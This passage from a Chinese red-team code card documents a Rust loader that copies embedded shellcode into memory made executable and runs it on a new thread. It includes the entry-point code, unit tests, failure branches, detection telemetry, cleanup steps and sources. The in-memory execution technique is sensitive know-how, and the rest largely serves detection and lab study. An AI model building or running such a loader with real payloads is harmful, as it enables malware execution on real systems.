/// run_with_args：整卡流程编排（参数化入口）；返回 Ok(()) 表示 --help、--selftest 或正式执行链正常收尾，
/// 返回 Err 表示受控失败。资源生命周期：region 在函数栈帧内构造，正常释放已在 execute_and_wait 内完成，
/// 早期 ? 返回由 Drop 或 detach+进程退出策略保证不会释放正在执行的代码页。
fn run_with_args<I: Iterator<Item = String>>(args: I) -> Result<(), CardError> {
    // parse_args 错误（E_ARG 1）在任何配置读取与内存动作之前返回
    let cli = parse_args(args)?;
    if cli.help {
        usage(); // --help 优先于一切：不读配置、不校验 shellcode_bin、不写 stderr 日志
        return Ok(());
    }
    let conf = load_config(&cli)?; // 四层合并、路径一致性校验，并设置 LOG_THRESHOLD
    let sc: &[u8] = EMBEDDED_SC; // 取编译期嵌入的只读切片（位于 EXE .rdata，运行期不读磁盘 .bin）
    validate_sc(sc)?; // 非空且 <=16 MiB，失败退出 1 (E_ARG)
    if cli.selftest {
        // 只读分支直接返回，不进入 allocate_and_protect
        return run_selftest(&conf, sc);
    }
    let mut region = allocate_and_protect(sc)?; // RW 分配 → 复制 → RX 改保护 → FlushInstructionCache
    execute_and_wait(&mut region, &conf)?; // CreateThread → WaitForSingleObject → CloseHandle → VirtualFree
    Ok(()) // 正常路径最后一条 stderr 日志为 execute_and_wait 内的 mem.freed，与示例一致
}
/// run：正式运行的薄封装，把进程真实 argv（去掉 argv[0] 可执行路径）交给 run_with_args；无独立失败分支。
fn run() -> Result<(), CardError> {
    run_with_args(std::env::args().skip(1))
}
/// main：程序入口。Ok 自然返回 0；Err 统一写 fatal JSONL 后按 e.code 调 std::process::exit 退出（1–4）。
/// 注意 std::process::exit 立即终止当前进程、不跑 main 栈帧析构，但此处 run 已返回、栈帧局部变量均已析构完毕。
fn main() {
    match run() {
        Ok(()) => {} // main 返回 () 时 Rust runtime 以 0 调用 ExitProcess，触发进程退出回收剩余 OS 资源
        Err(e) => {
            // e.short 与 e.detail 拼成 D02 4.1 约定的 "E_XXX: reason" 形式；detail 来源均不含换行和载荷原文
            let err_line = format!("{}: {}", e.short, e.detail);
            emit_log(3, "ERROR", "fatal", e.code, "loader aborted", Some(&err_line), None, None);
            std::process::exit(e.code); // 按 D02 第 5.1 节退出码 1–4 退出
        }
    }
}
```
条件：见卡头前提；正式路径需要自备载荷可从入口执行并以 `ret`（或自调用退出线程 API）结束才会走 `mem.freed` 后退出 0；若载荷调用 `ExitProcess` 则进程按载荷给定码立即结束，本卡后续 `CloseHandle`/`VirtualFree`/日志均不执行。
检测/噪声：成功路径依次产生 `config.loaded` → `mem.alloc.rw` → `mem.protect.rx` → `thread.create` → `thread.exited` → `handle.closed` → `mem.freed`；失败路径最后一条自产日志为 `fatal`（`level=ERROR`、`rc=1..4`、`err` 带短码）。Rust 自身未捕获 panic（本卡正常路径不触发）会输出多行非 JSONL panic 文本并以 101 退出。

### 13. `#[cfg(test)]` 纯函数离线单元测试

本段只在 `cargo test` 构建测试二进制时编译（`cargo build --release` 正式产物完全不包含这些测试函数与断言字符串，避免测试代码膨胀或改变 release 特征）。测试覆盖 `parse_u32_dec`、`parse_args`、`parse_json_into`（正常/重复键/类型错/尾随逗号/代理对）、`first_str` 优先级、`normalize_rel_path`、`json_escape`、`hex_prefix`、`fnv1a64` 标准测试向量与 `run_with_args` 的 `--help` 早退分支；**不修改环境变量、不改 `LOG_THRESHOLD`、不读文件、不调 Win32 API、不执行 shellcode**，可多线程并行跑（`run_with_args` 的 `--help` 分支只向 `stdout` 打印帮助文本后直接返回 `Ok`，不进入 `load_config`）。

```rust
// src/main.rs 第 13/13 段：#[cfg(test)] 纯函数离线单元测试
#[cfg(test)]
mod tests {
    // super::* 引入本文件私有函数；测试只调用纯内存逻辑，绝不触碰 VirtualAlloc/CreateThread 或环境变量
    use super::*;

    /// 辅助：把字符串切片数组转成 String 迭代器，模拟命令行 argv（不含程序名）。
    fn argv(list: &[&str]) -> std::vec::IntoIter<String> {
        list.iter().map(|s| s.to_string()).collect::<Vec<_>>().into_iter()
    }

    #[test]
    fn decimal_and_args_rules() {
        // parse_u32_dec：合法十进制与非数字/前导 +/溢出边界
        assert_eq!(parse_u32_dec("0"), Some(0));
        assert_eq!(parse_u32_dec("30000"), Some(30_000));
        for bad in ["", "+1", " 5", "12a", "4294967296"] {
            assert_eq!(parse_u32_dec(bad), None, "should reject {bad}");
        }
        // 默认参数：wait_ms=0 代表 INFINITE，selftest/help 均为 false
        let def = parse_args(argv(&[])).expect("default args ok");
        assert_eq!(def.wait_ms, 0);
        assert!(!def.selftest && !def.help);
        // 显式参数解析与越界拒绝
        let o = parse_args(argv(&["--selftest", "--wait-ms", "1500", "--log-level", "WARN"]))
            .expect("valid override");
        assert!(o.selftest && o.wait_ms == 1500 && o.log_level.as_deref() == Some("WARN"));
        for bad in [vec!["--wait-ms", "600001"], vec!["--remote-pid", "1234"], vec!["--config"]] {
            let e = parse_args(argv(&bad)).expect_err("invalid cli must fail");
            assert_eq!((e.code, e.short), (1, "E_ARG"));
        }
    }

    #[test]
    fn json_strict_and_type_split() {
        // 正常提取两个字符串字段；转义代理对可正确还原为 Unicode 字符
        let f = parse_json_into("{\"log_level\":\"WARN\",\"shellcode_bin\":\"./payload/shellcode.bin\"}")
            .expect("valid config");
        assert_eq!(f.log_level.as_deref(), Some("WARN"));
        let emoji = parse_json_into("{\"extra\":\"\\uD83D\\uDE00\"}").expect("surrogate pair ok");
        assert_eq!(emoji.unknown_keys, 1);
        assert!(emoji.log_level.is_none());
        // 重复键、尾随逗号、BOM 外的语法垃圾与顶层非对象都归 E_JSON(3)
        for bad in [
            "{\"log_level\":\"INFO\",\"log_level\":\"DEBUG\"}", "{\"log_level\":\"INFO\",}",
            "{\"log_level\":NaN}", "[1,2]", "{\"log_level\":\"INFO\"} trailing",
        ] {
            let e = parse_json_into(bad).expect_err("bad json rejected");
            assert_eq!((e.code, e.short), (3, "E_JSON"), "case: {bad}");
        }
        // 已知字段非字符串语法上合法，但类型不符必须区分成 E_VERIFY(3)
        let e = parse_json_into("{\"log_level\":5}").expect_err("type mismatch");
        assert_eq!((e.code, e.short), (3, "E_VERIFY"));
    }

    #[test]
    fn merge_and_label_helpers() {
        let c = "CLI".to_string();
        let e = "ENV".to_string();
        let j = "JSON".to_string();
        // first_str 四层优先级依次回退
        assert_eq!(first_str(Some(&c), Some(e.clone()), Some(&j), "DEF"), "CLI");
        assert_eq!(first_str(None, Some(e), Some(&j), "DEF"), "ENV");
        assert_eq!(first_str(None, None, Some(&j), "DEF"), "JSON");
        assert_eq!(first_str(None, None, None, "DEF"), "DEF");
        // Windows 路径分隔符、./ 前缀与大小写归一化
        assert_eq!(normalize_rel_path("./payload\\SHELLCODE.bin"), normalize_rel_path("payload/shellcode.bin"));
        // JSON 转义保留原中文字符，不破坏 UTF-8；前 16 字节 hex 前缀与 UTC 时间戳格式稳定
        assert_eq!(json_escape("中\"\\ \n"), "中\\\"\\\\ \\n");
        assert_eq!(hex_prefix(&[0x31, 0xC0, 0xC3], 16), "31c0c3");
        // FNV-1a 64 公开测试向量：空串 offset basis 与单字节 'a' 的标准结果
        assert_eq!(fnv1a64(b""), 0xcbf2_9ce4_8422_2325);
        assert_eq!(fnv1a64(b"a"), 0xaf63_dc4c_8601_ec8c);
    }

    #[test]
    fn help_short_circuits() {
        // run_with_args 收到 --help 时不读配置、不分配内存、不建线程，直接 Ok；即使附带坏参数也先被 parse 拒
        assert!(run_with_args(argv(&["--help"])).is_ok());
        assert_eq!(run_with_args(argv(&["--bad-flag"])).expect_err("bad flag").code, 1);
    }
}
```
条件：见卡头前提；运行 `cargo test --release --target x86_64-pc-windows-msvc` 需 MSVC 链接环境，且编译测试目标时 `payload/shellcode.bin` 同样必须存在（第 1 段 `include_bytes!` 无条件展开），但测试执行期间不读取也不执行它。
检测/噪声：`cargo test` 在构建期启动 `rustc`/`link.exe` 并生成 `target` 下测试可执行文件（构建期 Sysmon 1/文件写入）；测试运行只启动测试宿主进程本身并输出文本测试结果，**不会**执行加载器的 `CreateThread` 或 `VirtualAlloc` 代码路径，也不会产生 shellcode 线程遥测。

## 预期行为与失败分支

正常链路（默认 `wait_ms=0` 即 `INFINITE`）：进程启动时磁盘 EXE 的 `.rdata` 已含 `include_bytes!` 嵌入的载荷；`run` 解析参数并合并四层配置，确认 `shellcode_bin` 标签与嵌入路径一致后，`allocate_and_protect` 调 `VirtualAlloc` 建私有 RW 页 → `copy_nonoverlapping` 把字节从只读 `.rdata` 拷进私有 RW 页 → `VirtualProtect` 改 RX → `FlushInstructionCache`。随后 `execute_and_wait` 经两次 `transmute` 得到线程入口并 `CreateThread` 在本进程建线程；默认 `WaitForSingleObject(h, INFINITE)` 阻塞到线程退出后，依次 `GetExitCodeThread`（只记 `msg`）、`CloseHandle`、输出 `thread.exited`/`handle.closed`、`VirtualFree(MEM_RELEASE)` 并输出 `mem.freed`，最后 `main` 返回 0。用 `31 C0 C3` 测试桩时线程立即 `ret`，系统线程包装器以 0 调 `ExitThread`，因此通常在毫秒级看到全部成功日志。

| 场景 | 程序行为与可观察结果 | 退出码 | 短码与日志事件 |
| --- | --- | --- | --- |
| `--help`（未同时夹带非法参数） | `parse_args` 先扫完整段参数后打印帮助文本到 `stdout`，不读配置、不碰环境合并与内存；若 `--help` 后另有未知参数仍报 `E_ARG` | 0 | `E_OK`（无 `stderr` 日志） |
| `--selftest` 正常 | 读可选配置 → 合并校验 → 输出 `stdout` 单行 JSON（`alloc_executed=false`、`thread_created=false`、`embedded_bytes`、`head16_hex` 与 `fnv1a64`），退出 0；无私有可执行页与线程 | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| 默认 `31 C0 C3` 测试桩完整执行 | 分配 RW → 复制 → 改 RX → 建线程 → `WAIT_OBJECT_0` → 线程退出码 0 → 关闭句柄 → 释放页 | 0 | `E_OK`（事件序列与 JSONL 示例一致，DEBUG 级别多 `mem.copy`） |
| 自备载荷死循环（如 `EB FE`）或驻留型自备载荷，`wait_ms=0` | 主线程持续阻塞在 `WaitForSingleObject(h, INFINITE)`；私有 RX 页一直存在且运行线程起始地址不在已加载模块内；直到外部结束该进程，OS 回收线程与内存 | 由终止方式决定（如 Ctrl+C 对应 `0xC000013A`） | 有 `mem.protect.rx`/`thread.create`，**无** `thread.exited`/`mem.freed`；不写 `fatal`（非程序主动退出） |
| `--wait-ms <非0>` 超时且载荷未退出（如 `EB FE` 配 `--wait-ms 2000`） | 到点 `WAIT_TIMEOUT`：关闭线程句柄（不杀线程）→ `region.detach()` 保留页不释放 → 写 WARN → `main` 写 `fatal` → `process::exit(2)`，进程退出由内核终止线程并回收私有页 | 2 | `E_TIMEOUT`（`thread.timeout` + `fatal`） |
| `WaitForSingleObject` 返回 `WAIT_FAILED` | 先取 last-error 再关句柄、detach 页不释放，按 last-error 分类退出，由 OS 回收 | 2 或 4 | `E_INTERNAL` / `E_PERM`（`fatal`） |
| 运行期 `--shellcode-bin`/`CSKF_SHELLCODE_BIN`/`shellcode_bin` 改成别的路径 | 在 `VirtualAlloc` 前拒绝，说明 `include_bytes!` 已编译固定，须改源码重编译 | 3 | `E_VERIFY`（`fatal`） |
| `--wait-ms` 越界（>600000）或非十进制、`--log-level` 非法、未知参数/缺值、`shellcode_bin` 含 `..`、嵌入为空或超 16 MiB | 参数或载荷范围校验失败，不分配内存、不建线程 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config` 或 `CSKF_CONFIG` 文件不存在或指向目录 | 文件层按显式配置拒绝，不回退默认值 | 1 | `E_ARG`（`fatal`） |
| 配置文件读取权限被拒 | 文件层 I/O 权限分类退出 | 4 | `E_PERM`（`fatal`） |
| JSON 语法错、重复键、尾随逗号、`NaN`、BOM、非 UTF-8、空文件、非对象、>1 MiB、深度 >64 | 配置解析拒绝，不进入 Win32 调用链 | 3 | `E_JSON`（`fatal`） |
| JSON `log_level`/`shellcode_bin` 值非字符串 | 语法解析通过后类型断言拒绝 | 3 | `E_VERIFY`（`fatal`） |
| `VirtualAlloc`/`VirtualProtect`/`CreateThread` 被系统或 EDR 拒绝/资源不足 | `VirtualAlloc` 空指针立即读 last-error；其余取 `Error::code()` 低 16 位；未建线程或已建未执行安全时由 `Drop` 释放私有页 | 1、2 或 4 | `E_ARG`(87) / `E_PERM`(5,6) / `E_INTERNAL`（`fatal`） |
| 自备载荷内部调用 `ExitProcess(n)` 或自身崩溃（访问违例等） | 整个宿主进程被载荷直接结束或异常终止，后续 `CloseHandle`/`VirtualFree`/`mem.freed` 不执行 | 由载荷或异常码决定（非 D02） | 停在崩溃前的日志（如 `thread.create`）；若有子进程/异常崩溃转储事件另见系统遥测 |
| 程序自身出现未捕获 Rust panic（正常代码路径不主动 panic） | Rust 默认 panic 运行时向 `stderr` 打印多行非 JSONL 文本（含 `src\main.rs` 路径），随后以 101 退出 | 101（非 D02 范围） | 非 JSONL 的 `panicked at src\main.rs:...` 文本 |

## 对应检测观测

以下观测按本卡调用链静态推导并参照 [进程注入家族检测映射](../../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[T1055 进程注入子技术对照](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 与 [T1620/T1106 注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md) 整理。本卡证据状态为 `文档核对`，**未实机编译运行、未采集事件**，字段名以目标 Windows build 的事件 manifest 为准；具体 Sigma/YARA 规则名与阈值**写卡时回填**（可在隔离靶场基线测试后补写）。检测思路与规则目录见 [Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md) 与 [Windows 日志分析 README](../../../../检测响应/Windows日志分析/README.md)。

- **静态磁盘特征（EXE 未运行时即可核对）**：
  - 体积与节布局：含静态 Rust `std` 的 release 产物体积偏大（即便 `opt-level=3, lto=true, strip=true` 仍通常是数百 KiB 级，非几百字节 stub）；用 Windows SDK 自带 `dumpbin /headers target\release\rust_sc_loader.exe` 查看节表，重点看 `.text`、`.rdata` 以及新版工具链可能存在的 `.rustc` 节（`.rustc` 节出现的具体 rustc 起始版本未逐版本核对，**写卡时回填**；有则强指示 Rust，无则不能排除）。
  - `.rdata` 双料痕迹：一是**明文嵌入的载荷字节**——`include_bytes!` 不压缩不加密，磁盘 EXE 内可直接搜到自备 shellcode 序列；注意 3 字节测试桩 `31 C0 C3` 极短且通用，拿它单独写 YARA 会海量误报，只能用足够长且独特的自备测试字节序列做校验特征。二是 Rust 编译路径与 panic 串：ASCII 字符串 `src\main.rs`（反斜杠路径，位于 `.rdata`）、`/rustc/<40位commit>/library/...` 源路径与 `rustc` 相关版本/编译器字符串、`core::panicking` 相关引用以及 `panicked at`、`called Option::unwrap() on a None value`、`index out of bounds` 等 panic 格式化文本。`strip = true` 去除符号表但不会清掉这些 `.rdata` 字符串。
  - 导入表特征：`VirtualAlloc`、`VirtualProtect`、`CreateThread`（以及本卡用到的 `WaitForSingleObject`、`VirtualFree`、`FlushInstructionCache`）作为直接导入项出现在 `kernel32.dll`（或对应 `api-ms-win-core-*`）IAT 中，用 `dumpbin /imports` 可见；同时伴随 `GetLastError`、堆分配、`GetStdHandle`/`WriteFile`、`ExitProcess` 等 Rust `std` 基础导入。所以口径是「业务加载 API 直接进 IAT、导入 DLL 类型少但函数并非只有三五个」，与 IAT 几乎空白（纯动态哈希解析）或 IAT 只有 Go 运行时函数而 API 以字符串延迟解析的形态相区别。
  - **误报与判读纪律**：合法 Rust 程序（ripgrep、fd、Rust 编写的系统工具）普遍带有 `src\main.rs`、`core::panicking`、`/rustc/` 字符串；正常多线程软件也常导入 `CreateThread`/`VirtualAlloc`/`VirtualProtect`（分配器、线程池、JIT 或图形库都可能调）。因此不能把「含 rustc 字符串」或「含这几个 IAT 项」当恶意规则单独使用，应组合「未签名/来源异常路径 + `.rdata` 异常高熵块或已知测试载荷序列 + IAT 组合 + 运行时私有页 RW→RX 与私有起始线程」多条件关联。库内检测映射与 YARA 规则方向见上列链接，卡专属规则名写卡时回填。
- **Sysmon 1 / 4688 进程创建**：直接运行加载器必有本进程创建事件。Sysmon 1 关键字段：`Image`（指向临时目录或未签名 `rust_sc_loader.exe`）、`CommandLine`（若带 `--selftest`、`--config` 等参数会原样记录）、`ParentImage`/`ParentCommandLine`（例如从 `powershell.exe` 或 `cmd.exe` 手动启动，若从文档宏或脚本宿主间接启动则父子关系更值得关联）、`Hashes`、`Signed`/`Signature`（本地 `cargo build` 产物默认无 Authenticode 签名）、`IntegrityLevel`。默认测试桩不产生子进程；若自备测试载荷再启动子进程，会额外产生 `ParentImage` 为本加载器的第二条 Sysmon 1（异常父子链线索）。构建期 `cargo.exe` → `rustc.exe` → `link.exe` 链属于开发行为，应与运行期分开建基线。
- **Sysmon 8 与 Sysmon 10 的边界（重点纠偏）**：本卡用 `CreateThread` 在**同一进程内**创建线程，**正常情况下不产生 Sysmon 8（`CreateRemoteThread`）**，因为 Sysmon 8 针对跨进程远程线程创建（要求目标进程与调用线程所在进程不同）；清单中的「Sysmon 1/8」在本卡纯本进程形态下典型只见 Sysmon 1。同样，本进程内 `VirtualAlloc`/`VirtualProtect`/`CreateThread` 不调用 `OpenProcess` 打开外部进程句柄，因此**也不产生 Sysmon 10（`ProcessAccess`）**。只有改造为向其他 `<TARGET_PID>` 注入的变体（不在本卡范围）才会典型出现 Sysmon 8（`SourceImage`、`TargetImage`、`TargetProcessId`、`StartAddress`、`StartFunction`）与 Sysmon 10（`GrantedAccess` 含 `PROCESS_CREATE_THREAD` 0x2、`PROCESS_VM_OPERATION` 0x8、`PROCESS_VM_WRITE` 0x20 等位组合）。不能因「没看到 Sysmon 8/10」就判定没有执行 shellcode。若载荷自身发起网络连接，另见 Sysmon 3（`NetworkConnect`）/22（`DnsQuery`），本卡加载代码自身无网络。
- **私有 RW→RX 页翻转、线程起始地址与内存扫描**：
  - Sysmon **没有**通用的页保护修改事件；观测 `VirtualProtect` 需要 ETW-TI（Provider `Microsoft-Windows-Threat-Intelligence`，通常要求 Anti-Malware PPL/LightProtection 权限消费）中的内存保护变更事件（底层 `NtProtectVirtualMemory`：可观测基址、区域大小、`OldProtect`=`PAGE_READWRITE`(`0x04`) → `NewProtect`=`PAGE_EXECUTE_READ`(`0x20`) 及调用栈/RIP 落在加载器映像 `.text`）与分配事件（`NtAllocateVirtualMemory`）；具体字段名随 Windows build 变化，需按本机 manifest 核对（**写卡时回填**）。
  - 线程创建侧：内核线程创建回调（EDR 驱动 `PsSetCreateThreadNotifyRoutine`）与 ETW `Microsoft-Windows-Kernel-Process` 的 ThreadStart 类事件（`ProcessID`、`ThreadID`、起始地址字段以本机 manifest 为准）能看到新线程入口落在 `MEM_PRIVATE` 而非已加载 PE 模块（`MEM_IMAGE`）内的现象。将线程起始地址与 `VirtualQuery`/`VirtualQueryEx` 返回的 `MEMORY_BASIC_INFORMATION`（`Type=MEM_PRIVATE`、`State=MEM_COMMIT`、`Protect=PAGE_EXECUTE_READ` 或 RW）及模块列表对照，是识别本类加载器的核心动态证据。
  - 内存扫描时机：`EB FE` 自旋桩线程永不退出，`WaitForSingleObject(h, INFINITE)` 让整个观测窗口内私有 RX 页稳定存在，扫描器（pe-sieve/Moneta 类）可看到无磁盘映像 backing 的可执行私有页；而 `31 C0 C3` 退出后本卡立即 `VirtualFree`，事后快照中该区域已释放。周期性 `VirtualQueryEx`（如 10–50 ms 间隔，具体开销靶场自测）还能捕获「分配 RW → 复制 → 改 RX → 释放」的生命周期曲线。若开启 ETW/驱动监控的隔离靶场做规则验证，采样脚本可参考 [注入验证靶进程与观测脚本](../注入验证靶进程与观测脚本.md) 中的 `VirtualQueryEx` 页属性统计思路（只读查询、不改目标内存）。
- **ATT&CK 编号与适用说明**：清单行回填 **`T1055` Process Injection**（<https://attack.mitre.org/techniques/T1055/>）与 **`T1106` Native API**（<https://attack.mitre.org/techniques/T1106/>）。需向读者说明：T1055 主要是把代码注入/写入**其他进程**执行的技术族，本卡纯「当前进程自分配自执行」形态在行为归类上更贴近 **`T1620` Reflective Code Loading**（<https://attack.mitre.org/techniques/T1620/>）的内存内执行概念，而直接调用 `VirtualAlloc`/`VirtualProtect`/`CreateThread` 等 Win32 API 属于 T1106 层面；T1055 在这里按清单作为进程注入家族对照编号保留，一旦改造为跨进程写入目标 PID 则由「本进程自加载」转为典型 T1055 观测场景（届时 Sysmon 8/10 也会出现）。库内映射见 [进程注入家族检测映射](../../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 与上面 T1055/T1106 对照文档；本卡专属规则名与阈值写卡时回填。

## 清理与回滚

本卡编写过程只创建本 Markdown 文件，未编译、未运行、未改系统配置。在隔离虚拟机或一次性临时目录实际构建与运行后，按以下步骤回滚与复验（PowerShell 命令均在自建项目临时目录内执行，先核对路径再删）：

- **运行中的进程回滚**：
  - 对 `31 C0 C3` 短测试桩或正常走完 `--selftest` 的运行，程序已自行 `CloseHandle`、`VirtualFree` 并退出，无需额外清理进程；`--selftest` 本来就不分配内存页。
  - 对 `EB FE` 自旋桩、`--wait-ms 0` 无限等待或载荷长期驻留的情形，在**隔离靶机**上用 CIM 先核对进程可执行路径确为自建靶场产物，再只结束该 PID（不要用不带路径核对的宽泛 `taskkill /IM`）：

    ```powershell
    Get-CimInstance Win32_Process -Filter "Name='rust_sc_loader.exe'" |
      Select-Object ProcessId, ExecutablePath, CommandLine
    # 核对 ExecutablePath 属于本次隔离实验临时目录后执行（把 <确认后的PID> 换成上一步核对到的数字）：
    # Stop-Process -Id <确认后的PID> -Force
    Get-Process rust_sc_loader -ErrorAction SilentlyContinue
    ```

    进程退出后，Windows 内核自动终止其全部线程并回收全部私有 `VirtualAlloc` 内存（包括超时/`detach` 分支刻意保留未手动释放的页）；不需要也不应该手工去改其他进程内存做清理。
- **删除构建与测试产物**：确认当前目录是本次自建的临时 Cargo 项目根（例如路径含你的实验临时目录前缀），再删除 `target/`、自备 `<SHELLCODE_BIN>` 测试桩、临时 `cskf.json` 与日志文件：

  ```powershell
  # 先打印并人工确认路径，防止在仓库根目录误删
  Get-Location
  Remove-Item -Recurse -Force .\target -ErrorAction SilentlyContinue
  Remove-Item -Force .\payload\shellcode.bin, .\cskf.json, .\verify.jsonl -ErrorAction SilentlyContinue
  # 若整个 cskf-rust-loader 目录就是一次性临时目录，退出该目录后直接删除整个目录最彻底
  ```

  本卡按协作要求不修改仓库 README 或交接表，仓库中只应存在本卡 Markdown；不要把编译出的 `.exe`、`.pdb`、`payload/*.bin`、`Cargo.lock` 构建缓存或运行日志提交进版本库。
- **恢复环境变量与采集配置**：若测试 shell 中临时设过 `CSKF_*` 变量，在对应会话清除并核对为空（Bash 用 `unset CSKF_CONFIG CSKF_LOG_LEVEL CSKF_SHELLCODE_BIN`）：

  ```powershell
  Remove-Item Env:CSKF_CONFIG, Env:CSKF_LOG_LEVEL, Env:CSKF_SHELLCODE_BIN -ErrorAction SilentlyContinue
  Get-ChildItem Env:CSKF_* -ErrorAction SilentlyContinue
  ```

  若为了观测临时调整过 Sysmon 配置或开启过自建 ETW/logman 会话，用实验前备份恢复（如 `sysmon64.exe -c <备份配置.xml>`），停止自建采集会话并删除临时 `.etl`/`.evtx`/抓包副本（其中若含命令行或其他实验数据先按 D17 脱敏要求处理，不提交正式卡）；复验命令行窗口或 `tasklist` 中无残留 `rust_sc_loader.exe`、采集配置与实验前一致，或最稳妥直接恢复快照。

## 来源与许可

### 库内文件与规范

- [数据契约](../../../../../项目文档/数据契约.md)（代码卡卡头、分段拼合、收尾四节与退出码/链接约定）、[写作规范](../../../../../项目文档/写作规范.md)（直接陈述事实与详尽注释要求）、[代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符表、四层注入、JSON Lines 字段与脱敏、退出码 0–4 与 Rust 1.79+ 基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（第十一节 R-C2X-188 清单行）。按用户任务约束，本次只写目标卡文件，未更新 README 与交接清单，未执行 git。
- 同族加载器与机制对照：[GoShellcode加载器.md](../../../../检测响应/免杀与终端规避/代码卡/loader/GoShellcode加载器.md)（R-C2X-42：Go 工具链体积/导入表/IAT 延迟解析对照与 `31 C0 C3` 测试桩思路）、[内存保护](../../../../二进制/漏洞利用与开发/Shellcode命令卡/内存保护.md)（RW/RX/RWX 权限语义）、[注入验证靶进程与观测脚本.md](../注入验证靶进程与观测脚本.md)（`VirtualQueryEx` 私有页观测与 ctypes 位宽约定）。
- 检测映射与来源说明：[进程注入家族/检测映射.md](../../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[Sysmon日志采集/README.md](../../../../检测响应/Sysmon日志采集/README.md)、[Sigma规则/README.md](../../../../检测响应/Sigma规则/README.md)、[YARA文件规则/README.md](../../../../检测响应/YARA文件规则/README.md)、[Windows日志分析/README.md](../../../../检测响应/Windows日志分析/README.md)、[T1055-进程注入子技术对照与关键命令注释.md](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[T1620-T1106-反射加载与本机API执行注释.md](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)、[来源说明：进程注入家族](../../../../参考资料/来源说明/红队与对抗/进程注入家族.md)、[来源说明：PE格式与加载器](../../../../参考资料/来源说明/红队与对抗/PE格式与加载器.md)、[来源说明：隔离实验规范](../../../../参考资料/来源说明/红队与对抗/隔离实验规范.md)。

### 官方文档与工具链出处

本次为离线静态撰写与文档核对，未在编写机联网重抓页面或执行 `cargo build`；下表 URL 为对应官方文档固定地址，页面实时版本与 `ms.date` 以官方站点为准，工具链版本基线按 D02 第 8 节（2026-12-22 核对记录）与 R-C2X-188 清单行（Rust 1.75+、`windows` 0.58）书写。

| 标题 | 发布者 | 原始地址 | 版本/适用范围与核对点 | 许可 |
| --- | --- | --- | --- | --- |
| `windows` crate / windows-rs 仓库 | Microsoft（microsoft/windows-rs） | <https://github.com/microsoft/windows-rs> ；<https://crates.io/crates/windows/0.58.0> | `windows` 0.58（`0.58.0`）：`VirtualAlloc` `Option<*const c_void>` 签名、`LPTHREAD_START_ROUTINE` 签名、API 返回 `windows::core::Result` | MIT |
| `include_bytes!` macro 文档；Cargo Profiles | The Rust Project | <https://doc.rust-lang.org/std/macro.include_bytes.html> ；<https://doc.rust-lang.org/cargo/reference/profiles.html> | 宏展开为 `&'static [u8; N]`、要求字符串字面量、相对当前源文件目录解析；`[profile.release]` 的 `opt-level`/`lto`/`strip` | MIT OR Apache-2.0（Rust 项目文档） |
| VirtualAlloc / VirtualProtect / VirtualFree functions | Microsoft Learn（Win32 Memory Management） | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualalloc> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualfree> | `MEM_COMMIT`/`MEM_RESERVE` 语义、页粒度保护、`lpflOldProtect` 可写要求、`MEM_RELEASE` 时 `dwSize=0` | 文档 CC BY 4.0；API 归 Microsoft |
| CreateThread / WaitForSingleObject / CloseHandle functions | Microsoft Learn（Win32 Threading / Handle / Synchronization） | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createthread> ；<https://learn.microsoft.com/en-us/windows/win32/api/synchapi/nf-synchapi-waitforsingleobject> ；<https://learn.microsoft.com/en-us/windows/win32/api/handleapi/nf-handleapi-closehandle> | 本进程线程入口 `LPTHREAD_START_ROUTINE`、`INFINITE` 等待语义、`CloseHandle` 只关句柄不终止线程 | 文档 CC BY 4.0；API 归 Microsoft |
| FlushInstructionCache / Memory Protection Constants | Microsoft Learn | <https://learn.microsoft.com/en-us/windows/win32/api/debugapi/nf-debugapi-flushinstructioncache> ；<https://learn.microsoft.com/en-us/windows/win32/memory/memory-protection-constants> | 写代码后刷新指令缓存契约；`PAGE_READWRITE=0x04`、`PAGE_EXECUTE_READ=0x20` | 文档 CC BY 4.0；API 归 Microsoft |
| Sysmon（Sysinternals）与 MITRE ATT&CK T1055 / T1106 / T1620 | Microsoft Sysinternals；The MITRE Corporation | <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> ；<https://attack.mitre.org/techniques/T1055/> ；<https://attack.mitre.org/techniques/T1106/> ；<https://attack.mitre.org/techniques/T1620/> | Sysmon 事件 1/8/10 覆盖范围（不含页保护翻转事件）；ATT&CK 编号与名称 | Sysinternals 许可；ATT&CK CC BY-SA 4.0 |

### 许可

本文文字与所附 Rust 源码（`src/main.rs`）及 `Cargo.toml` 示例均为项目原创内容，采用 MIT 许可（项目补写）。`windows` crate 及 Rust 工具链按其原许可（MIT / Apache-2.0 等）在隔离靶场单独获取使用，本卡不并入其源码；文中 Microsoft、Windows、Rust、MITRE ATT&CK 等名称与 API、事件号、技术编号归各自发布方所有，仅作出处标注与事实对照。文中不含真实 C2 地址、公网 IP、令牌、凭据、密钥或恶意载荷；测试桩 `31 C0 C3` 与 `EB FE` 为公开常见的基础 CPU 指令字节，仅用于无害教学观测。

取得日期：2026-12-23（编写日期；本次未联网重抓、未编译运行，证据状态为 `文档核对`）。

